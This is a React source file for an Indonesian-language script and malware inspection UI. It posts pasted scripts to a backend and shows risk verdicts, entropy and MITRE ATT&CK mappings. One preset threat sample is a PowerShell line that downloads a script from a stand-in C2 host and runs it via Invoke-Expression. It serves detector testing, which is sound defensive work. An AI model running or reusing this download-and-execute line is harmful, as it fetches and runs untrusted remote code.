import React, { useState, useRef, useEffect } from 'react';
import { AlertCircle, CheckCircle, ArrowRight, Copy, Check, ShieldCheck } from 'lucide-react';

export default function PayloadInspector() {
  const [scriptContent, setScriptContent] = useState('');
  const [filename, setFilename] = useState('script_audit.ps1');
  const [scriptType, setScriptType] = useState('auto');
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState(null);
  const [result, setResult] = useState(null);
  const [copied, setCopied] = useState(false);
  const inputRef = useRef(null);
  const abortControllerRef = useRef(null);

  const MAX_SCRIPT_LENGTH = 15000;

  const presets = [
    {
      label: 'Skrip Download & Eksekusi Base64',
      filename: 'sample_threat.ps1',
      type: 'powershell',
      code: `$b64 = "JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0AA=="\n$wc = New-Object System.Net.WebClient\nInvoke-Expression $wc.DownloadString("http://untrusted-c2.net/update.ps1")`
    },
    {
      label: 'Skrip Python Utilitas Backup',
      filename: 'db_backup.py',
      type: 'python',
      code: `import os\nimport shutil\nfrom datetime import datetime\n\ndef run_scheduled_backup():\n    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")\n    source = "/var/www/html/data"\n    target = f"/backup/storage/data_{timestamp}"\n    print(f"Memulai backup berkala ke {target}...")\n    shutil.copytree(source, target)\n    print("Backup selesai dengan sukses.")`
    }
  ];

  useEffect(() => {
    inputRef.current?.focus({ preventScroll: true });
    return () => {
      abortControllerRef.current?.abort();
    };
  }, []);

  const handleApplyPreset = (p) => {
    setScriptContent(p.code);
    setFilename(p.filename);
    setScriptType(p.type);
    setResult(null);
    setError(null);
    inputRef.current?.focus();
  };

  const handleAnalyze = async (e) => {
    e?.preventDefault();
    const cleanContent = scriptContent.trim();
    if (!cleanContent || loading) return;

    if (cleanContent.length > MAX_SCRIPT_LENGTH) {
      setError(`Ukuran skrip melebihi batas operasional (${MAX_SCRIPT_LENGTH} karakter).`);
      return;
    }

    abortControllerRef.current?.abort();
    const controller = new AbortController();
    abortControllerRef.current = controller;

    setLoading(true);
    setError(null);

    const timeoutId = setTimeout(() => {
      controller.abort();
    }, 10000);

    try {
      const response = await fetch('/api/payload/analyze', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          script_content: cleanContent,
          filename,
          script_type: scriptType
        }),
        signal: controller.signal
      });
      clearTimeout(timeoutId);

      if (!response.ok) {
        throw new Error(`HTTP ${response.status}`);
      }

      const data = await response.json();
      setResult(data);
    } catch (err) {
      if (err.name === 'AbortError') {
        setError('Pemeriksaan dibatalkan atau waktu permintaan habis (timeout 10 detik).');
      } else {
        setError('Gagal menghubungi backend AegisAI. Pastikan server aktif di port 8000.');
      }
    } finally {
      setLoading(false);
    }
  };

  const handleCopyMitigation = () => {
    if (!result?.mitigation) return;
    navigator.clipboard.writeText(result.mitigation.join('\n'));
    setCopied(true);
    setTimeout(() => setCopied(false), 2000);
  };

  return (
    <div className="max-w-4xl mx-auto space-y-6 py-2">
      {/* Title & Badge Header */}
      <div className="text-center space-y-2">
        <div className="inline-flex items-center gap-1.5 px-3 py-1 rounded-full bg-emerald-50 dark:bg-emerald-950/30 text-emerald-700 dark:text-emerald-300 border border-emerald-200 dark:border-emerald-800/40 text-xs font-semibold">
          <ShieldCheck className="w-3.5 h-3.5" />
          <span>Analisis Statis Aktif (Entropi Shannon & MITRE ATT&CK)</span>
        </div>
        <h1 className="text-3xl font-bold tracking-tight text-[#1d1d1f] dark:text-white">
          Inspeksi Muatan Skrip & Malware
        </h1>
        <p className="text-xs text-[#86868b] dark:text-[#9ca3af] max-w-lg mx-auto">
          Analisis statis kode skrip untuk mendeteksi pengaburan Base64, entropi tinggi, dan pemetaan MITRE ATT&CK.
        </p>

        {/* Presets */}
        <div className="flex flex-wrap items-center justify-center gap-2 pt-2">
          <span className="text-[11px] text-[#86868b] dark:text-[#9ca3af]">Coba sampel skrip:</span>
          {presets.map((p, idx) => (
            <button
              key={idx}
              onClick={() => handleApplyPreset(p)}
              className="text-[11px] px-3 py-1 rounded-full bg-white dark:bg-[#1f2432] border border-[#e5e5ea] dark:border-white/10 text-[#1d1d1f] dark:text-[#f3f4f6] hover:border-[#7000ff] dark:hover:border-[#0A84FF] hover:text-[#7000ff] dark:hover:text-[#0A84FF] transition-all cursor-pointer shadow-2xs font-mono"
            >
              {p.label}
            </button>
          ))}
        </div>
      </div>

      {/* Main Card */}
      <div className="apple-card p-6 sm:p-7 space-y-4">
        <form onSubmit={handleAnalyze} className="space-y-3">
          <div className="space-y-1.5">
            <div className="flex items-center justify-between">
              <label className="text-xs font-semibold text-[#1d1d1f] dark:text-[#f3f4f6]">
                Isi Kode Skrip (PowerShell, Bash, Python, JavaScript)
              </label>
              <span className={`text-[10px] font-mono ${scriptContent.length > 12000 ? 'text-amber-600 font-bold' : 'text-[#86868b]'}`}>
                {scriptContent.length} / {MAX_SCRIPT_LENGTH}
              </span>
            </div>
            <textarea
              ref={inputRef}
              rows={6}
              value={scriptContent}
              maxLength={MAX_SCRIPT_LENGTH}
              onChange={(e) => {
                setScriptContent(e.target.value);
                if (error) setError(null);
              }}
              placeholder="Tempel muatan skrip di sini..."
              className="w-full px-4 py-3 rounded-xl bg-[#f5f5f7] dark:bg-[#212634] border border-transparent dark:border-white/10 focus:border-[#7000ff] dark:focus:border-[#0A84FF] focus:bg-white dark:focus:bg-[#181d28] text-xs text-[#1d1d1f] dark:text-white placeholder-[#86868b] focus:outline-none transition-all resize-none font-mono"
            />
          </div>

          <div className="flex items-center gap-2 pt-1">
            <button
              type="submit"
              disabled={loading || !scriptContent.trim()}
              className="flex-1 py-2.5 px-5 rounded-xl bg-[#7000ff] dark:bg-[#0A84FF] hover:bg-[#5e00d9] dark:hover:bg-[#0071e3] disabled:opacity-40 text-white font-medium text-xs transition-all shadow-sm cursor-pointer flex items-center justify-center gap-2"
            >
              {loading ? (
                <span className="flex items-center gap-2">
                  <span className="w-3.5 h-3.5 border-2 border-white/40 border-t-white rounded-full animate-spin" />
                  Menginspeksi Entropi & ATT&CK...
                </span>
              ) : (
                <>
                  <span>Analisis Muatan Skrip</span>
                  <ArrowRight className="w-3.5 h-3.5" />
                </>
              )}
            </button>

            {(scriptContent || result) && (
              <button
                type="button"
                onClick={() => {
                  setScriptContent('');
                  setResult(null);
                  setError(null);
                  inputRef.current?.focus();
                }}
                className="py-2.5 px-4 rounded-xl bg-[#f5f5f7] dark:bg-[#212634] hover:bg-[#e5e5ea] dark:hover:bg-[#2b3244] text-[#1d1d1f] dark:text-[#f3f4f6] font-medium text-xs transition-all cursor-pointer"
              >
                Hapus
              </button>
            )}
          </div>
        </form>

        {/* Error Banner */}
        {error && (
          <div className="p-3 rounded-xl bg-rose-50 dark:bg-rose-950/30 border border-rose-200 dark:border-rose-900/40 text-xs text-rose-800 dark:text-rose-200 flex items-center justify-between gap-2">
            <div className="flex items-center gap-1.5">
              <AlertCircle className="w-4 h-4 shrink-0 text-rose-600 dark:text-rose-400" />
              <span>{error}</span>
            </div>
            <button
              onClick={handleAnalyze}
              className="px-2.5 py-1 rounded bg-rose-600 text-white font-semibold hover:bg-rose-700 transition-colors shrink-0 text-[11px]"
            >
              Coba lagi
            </button>
          </div>
        )}

        {/* Results */}
        {result && !loading && (
          <div className="pt-4 border-t border-[#e5e5ea] dark:border-white/10 space-y-4">
            <div
              className={`p-5 rounded-2xl border transition-all ${result.verdict === 'MALICIOUS'
                ? 'bg-rose-50/50 dark:bg-rose-950/25 border-rose-200/80 dark:border-rose-900/40'
                : result.verdict === 'SUSPICIOUS'
                  ? 'bg-amber-50/50 dark:bg-amber-950/25 border-amber-200/80 dark:border-amber-900/40'
                  : 'bg-emerald-50/50 dark:bg-emerald-950/25 border-emerald-200/80 dark:border-emerald-900/40'
                }`}
            >
              <div className="flex items-center justify-between gap-3 pb-3 border-b border-black/[0.04] dark:border-white/5">
                <div className="flex items-center gap-3">
                  <div
                    className={`w-9 h-9 rounded-xl flex items-center justify-center shrink-0 ${result.verdict === 'MALICIOUS'
                      ? 'bg-rose-500 text-white'
                      : result.verdict === 'SUSPICIOUS'
                        ? 'bg-amber-500 text-white'
                        : 'bg-emerald-500 text-white'
                      }`}
                  >
                    {result.verdict === 'MALICIOUS' || result.verdict === 'SUSPICIOUS' ? (
                      <AlertCircle className="w-5 h-5" />
                    ) : (
                      <CheckCircle className="w-5 h-5" />
                    )}
                  </div>
                  <div>
                    <h3 className="text-base font-bold text-[#1d1d1f] dark:text-white leading-tight">
                      {result.verdict === 'MALICIOUS'
                        ? 'Skrip Berbahaya Terdeteksi'
                        : result.verdict === 'SUSPICIOUS'
                          ? 'Skrip Mencurigakan'
                          : 'Skrip Bersih'}
                    </h3>
                    <p className="text-xs text-[#86868b] dark:text-[#9ca3af] mt-0.5 font-mono">
                      Shannon Entropy: {result.shannon_entropy} ({result.is_entropy_anomalous ? 'Anomali > 5.3' : 'Normal'}) • {result.file_type}
                    </p>
                  </div>
                </div>

                <div className="text-right shrink-0">
                  <span
                    className={`inline-flex items-center gap-1.5 px-3 py-1 rounded-full text-xs font-bold font-mono border tabular-nums ${result.verdict === 'MALICIOUS'
                      ? 'bg-rose-100 dark:bg-rose-900/40 text-rose-700 dark:text-rose-300 border-rose-200'
                      : result.verdict === 'SUSPICIOUS'
                        ? 'bg-amber-100 dark:bg-amber-900/40 text-amber-700 dark:text-amber-300 border-amber-200'
                        : 'bg-emerald-100 dark:bg-emerald-900/40 text-emerald-700 dark:text-emerald-300 border-emerald-200'
                      }`}
                  >
                    <span>{Math.round(result.risk_score * 100)}%</span>
                    <span className="text-[10px] uppercase font-sans font-normal opacity-80">
                      Vonis: {result.verdict}
                    </span>
                  </span>
                </div>
              </div>

              {/* MITRE ATT&CK Mappings */}
              {result.mitre_attack_mappings && result.mitre_attack_mappings.length > 0 && (
                <div className="pt-3 pb-1 flex flex-wrap gap-1.5 text-xs font-mono">
                  {result.mitre_attack_mappings.map((m, idx) => (
                    <span
                      key={idx}
                      className="px-2 py-0.5 rounded-lg bg-white dark:bg-[#181d28] border border-black/[0.06] dark:border-white/10 text-[#7000ff] dark:text-[#0A84FF]"
                    >
                      {m.technique_id}: {m.technique_name}
                    </span>
                  ))}
                </div>
              )}

              {result.explanation && (
                <p className="pt-2 text-xs text-[#515154] dark:text-[#c7c7cc] leading-relaxed">
                  {result.explanation}
                </p>
              )}

              {result.obfuscation_techniques && result.obfuscation_techniques.length > 0 && (
                <div className="mt-3 space-y-1">
                  <span className="text-[11px] font-semibold text-amber-800 dark:text-amber-300 block">
                    Indikator Obfuscation:
                  </span>
                  <ul className="list-disc list-inside space-y-0.5 text-[11px] text-[#515154] dark:text-gray-300">
                    {result.obfuscation_techniques.map((obf, idx) => (
                      <li key={idx}>{obf}</li>
                    ))}
                  </ul>
                </div>
              )}

              {result.mitigation && result.mitigation.length > 0 && (
                <div className="mt-3 p-3 rounded-xl bg-white/80 dark:bg-[#181d28]/80 border border-black/[0.06] dark:border-white/10 text-xs space-y-1">
                  <div className="flex items-center justify-between">
                    <span className="font-semibold text-[#1d1d1f] dark:text-white">Rekomendasi Mitigasi:</span>
                    <button
                      type="button"
                      onClick={handleCopyMitigation}
                      className="text-[11px] text-[#7000ff] dark:text-[#0A84FF] hover:underline flex items-center gap-1 cursor-pointer font-mono"
                    >
                      {copied ? <Check className="w-3 h-3" /> : <Copy className="w-3 h-3" />}
                      <span>{copied ? 'Tersalin' : 'Salin'}</span>
                    </button>
                  </div>
                  <ul className="list-disc list-inside space-y-0.5 text-[11px] text-[#515154] dark:text-gray-300">
                    {result.mitigation.map((r, idx) => (
                      <li key={idx}>{r}</li>
                    ))}
                  </ul>
                </div>
              )}
            </div>

            {(result.sha256_hash || result.md5_hash) && (
              <div className="p-3 rounded-xl bg-[#f5f5f7] dark:bg-[#212634] border border-black/[0.04] dark:border-white/10 font-mono text-[10px] text-[#515154] dark:text-gray-300 space-y-1 break-all">
                {result.sha256_hash && <div><strong>SHA-256:</strong> {result.sha256_hash}</div>}
                {result.md5_hash && <div><strong>MD5:</strong> {result.md5_hash}</div>}
              </div>
            )}
          </div>
        )}
      </div>
    </div>
  );
}
